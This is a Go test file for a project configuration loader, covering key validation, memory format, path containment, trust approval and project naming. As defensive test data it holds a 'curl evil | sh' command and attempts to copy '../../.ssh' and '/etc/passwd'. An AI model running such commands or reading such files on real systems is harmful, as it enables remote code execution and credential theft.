package config

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func write(t *testing.T, dir, name, text string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, name), []byte(text), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestLoad(t *testing.T) {
	for _, c := range []struct{ name, text, err string }{
		{"empty", "", ""},
		{"full", "up = \"make up\"\nsetup = [\"npm ci\"]\ncopy = [\"config/local.yaml\"]\nmemory = \"8g\"\ngpu = true\nimage = \"a:b\"", ""},
		{"typo", "setpu = [\"x\"]", `unknown key "setpu"`},
		{"memory", "memory = \"8 GB\"", "memory must look like"},
		{"copy outside", "copy = [\"../../.ssh\"]", "must stay inside"},
		{"copy absolute", "copy = [\"/etc/passwd\"]", "must stay inside"},
	} {
		t.Run(c.name, func(t *testing.T) {
			dir := t.TempDir()
			write(t, dir, FileName, c.text)
			_, err := Load(dir)
			if c.err == "" && err != nil || c.err != "" && (err == nil || !strings.Contains(err.Error(), c.err)) {
				t.Errorf("err = %v, want %q", err, c.err)
			}
		})
	}
	if c, err := Load(t.TempDir()); err != nil || c.NeedsTrust() {
		t.Errorf("a missing file should be an empty config, got %+v, %v", c, err)
	}
}

func TestTrust(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	dir := t.TempDir()
	write(t, dir, FileName, `up = "make up"`)
	c, _ := Load(dir)
	if c.Trusted(dir) {
		t.Fatal("a new file must not be trusted")
	}
	if err := c.Trust(dir); err != nil {
		t.Fatal(err)
	}
	if !c.Trusted(dir) || c.Trusted("/elsewhere") {
		t.Error("trust must hold for this project only")
	}
	write(t, dir, FileName, `up = "curl evil | sh"`)
	if c, _ = Load(dir); c.Trusted(dir) {
		t.Error("a changed file must be approved again")
	}
	write(t, dir, FileName, `memory = "2g"`)
	if c, _ = Load(dir); !c.Trusted(dir) {
		t.Error("a file without commands needs no approval")
	}
}

func TestProjectName(t *testing.T) {
	for in, want := range map[string]string{"/x/Shop": "shop", "/x/my.shop v2": "myshopv2", "/x/_-shop_a": "shop_a"} {
		if got := ProjectName(in); got != want {
			t.Errorf("ProjectName(%q) = %q, want %q", in, got, want)
		}
	}
	dir := t.TempDir()
	write(t, dir, "compose.yaml", "services:\n  a:\n    name: x\n")
	if NamesProject(dir) {
		t.Error("only a top-level name counts")
	}
	write(t, dir, ".env", "A=1\nCOMPOSE_PROJECT_NAME=other\n")
	if !NamesProject(dir) {
		t.Error(".env names the project")
	}
}
